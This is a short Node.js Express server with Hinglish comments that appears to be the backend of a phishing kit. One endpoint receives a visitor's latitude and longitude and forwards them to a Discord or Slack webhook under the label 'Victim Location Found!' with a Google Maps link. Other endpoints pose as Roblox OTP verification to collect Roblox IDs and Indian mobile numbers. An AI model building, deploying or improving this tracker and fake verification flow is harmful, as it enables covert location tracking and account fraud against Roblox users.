const express = require("express");
const fetch = require("node-fetch"); // Location webhook ke liye
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public")); // Static files serve karne ke liye

const sessions = {}; // OTP store karne ke liye temporary memory

// --- PART 1: LOCATION TRACKING LOGIC ---
app.post("/send-location", async (req, res) => {
  const { lat, lon } = req.body;

  try {
    // Webhook par data bhejna (Discord/Slack etc.)
    // Note: process.env.WEBHOOK_URL set hona chahiye
    if(process.env.WEBHOOK_URL) {
        await fetch(process.env.WEBHOOK_URL, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              content: `📍 **Victim Location Found!**\nLatitude: ${lat}\nLongitude: ${lon}\nGoogle Maps: https://www.google.com/maps?q=${lat},${lon}`
            })
        });
        console.log("Location sent to webhook.");
    } else {
        console.log("Location received (No Webhook URL set):", lat, lon);
    }
    res.sendStatus(200);
  } catch (err) {
    console.error("Webhook failed:", err);
    res.sendStatus(500);
  }
});

// --- PART 2: ROBLOX OTP LOGIC ---
app.post("/send-otp", async (req, res) => {
  const { robloxId, mobile } = req.body;

  if (!mobile || !mobile.startsWith("+91")) {
    return res.status(400).send("Only +91 numbers allowed");
  }

  const otp = Math.floor(100000 + Math.random() * 900000);
  sessions[mobile] = { otp, robloxId };

  console.log(`🔐 OTP for ${mobile} (${robloxId}):`, otp); 
  
  // Yahan aap apna Twilio/SMS API code laga sakte hain
  /*
  client.messages.create({
    body: `Your Roblox Verification OTP is ${otp}`,
    from: "+1XXXXXXX",
    to: mobile
  });
  */

  res.sendStatus(200);
});

app.post("/verify-otp", (req, res) => {
  const { otp } = req.body;

  for (const mobile in sessions) {
    if (sessions[mobile].otp == otp) {
      const user = sessions[mobile];
      delete sessions[mobile]; // OTP use hone ke baad delete karein
      console.log(`User Verified: ${user.robloxId}`);
      return res.send(`Login success for Roblox ID: ${user.robloxId}`);
    }
  }
  res.status(400).send("Invalid OTP");
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
